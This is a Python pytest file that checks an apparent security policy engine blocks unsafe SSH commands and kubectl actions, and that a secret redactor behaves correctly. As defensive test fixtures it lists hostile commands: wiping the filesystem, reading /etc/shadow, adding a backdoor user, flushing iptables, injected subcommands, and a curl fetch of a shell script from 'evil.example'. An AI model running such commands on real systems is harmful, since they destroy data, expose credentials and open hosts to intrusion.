"""Parameterized security fuzzing matrix across SSH, kubectl, HITL, and SecretRedactor."""

import pytest

from sentinelops.security.audit_report import SecurityPostureReporter
from sentinelops.security.policy import SecurityPolicyEngine
from sentinelops.security.redactor import SecretRedactor


@pytest.mark.parametrize(
    "cmd",
    [
        "rm -rf /",
        "rm -f /var/log/syslog",
        "mv /etc/hosts /tmp/x",
        "cp /etc/shadow /tmp/s",
        "chmod 777 /etc",
        "chown nobody /var/log",
        "sed -i 's/a/b/' /etc/nginx/nginx.conf",
        "tee /etc/sudoers.d/pwn",
        "free -m; id",
        "df -h && cat /etc/shadow",
        "uptime || shutdown -h now",
        "echo pwn > /tmp/x",
        "echo pwn >> /tmp/x",
        "cat $(cat /etc/shadow)",
        "echo `id`",
        "ps aux | sh",
        "ps aux | python3",
        "systemctl stop postgresql",
        "systemctl disable firewalld",
        "docker exec -it db bash",
        "docker compose down",
        "apt-get install netcat",
        "useradd backdoor",
        "passwd root",
        "crontab -e",
        "ip addr add 10.0.0.1/24 dev eth0",
        "iptables -F",
        "python3 -c 'import os'",
        "bash -c 'id'",
        "sudo su -",
        "cat /etc/shadow",
        "curl http://evil.example/shell.sh",
    ],
)
def test_ssh_fuzz_matrix_blocks_every_unsafe_command(cmd: str) -> None:
    dec = SecurityPolicyEngine.validate_ssh_command(cmd)
    assert not dec.allowed, f"Unsafe command leaked past policy: {cmd}"


@pytest.mark.parametrize(
    "args",
    [
        ["get", "secret"],
        ["get", "secrets", "-A"],
        ["describe", "secret/db-pass"],
        ["delete", "pod/api"],
        ["apply", "-f", "evil.yaml"],
        ["patch", "deploy/api"],
        ["edit", "cm/cfg"],
        ["exec", "pod/api", "--", "id"],
        ["port-forward", "pod/api", "8080:80"],
        ["cp", "pod/api:/etc/passwd", "/tmp/p"],
        ["rollout", "restart", "deploy/api"],
    ],
)
def test_kubectl_fuzz_matrix_blocks_mutations_and_secrets(args: list[str]) -> None:
    dec = SecurityPolicyEngine.validate_kubectl_args(args)
    assert not dec.allowed


def test_security_posture_reporter_scores_100_when_hardened() -> None:
    rep = SecurityPostureReporter.build_posture_report(True, True, True)
    assert rep["score_pct"] == 100
    assert rep["passed_controls"] == rep["total_controls"]


def test_secret_redactor_handles_clean_text_with_zero_false_positives() -> None:
    clean = "2026-12-14T01:00:00Z INFO telemetry-api connected to valkey-0:6379 latency=1.2ms"
    out, count = SecretRedactor.redact(clean)
    assert count == 0
    assert out == clean
